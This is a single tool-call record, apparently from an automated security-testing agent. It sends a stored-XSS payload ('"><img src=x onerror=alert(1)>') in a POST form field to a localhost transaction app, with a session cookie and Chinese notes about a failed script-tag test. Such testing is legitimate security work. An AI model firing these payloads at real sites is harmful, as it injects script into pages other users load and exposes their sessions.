# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302; then GET /transactions to check encoding; cookie 失效则重新登录","directly_call_identifier":"xss_img_onerror_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E","https":"auto","method":"POST","post-params":"name=\"\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026email=xss2@test.com\u0026amount=2","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/add_transaction"},"next_movements":[{"content":"script 标签已被 HTML 转义(\u0026lt;script\u0026gt;)判 fail；继续提交 \"\u003e\u003cimg src=x onerror=alert(1)\u003e 复核未转义输出","id":"xss_stored_script","op":"doing"}]}
```

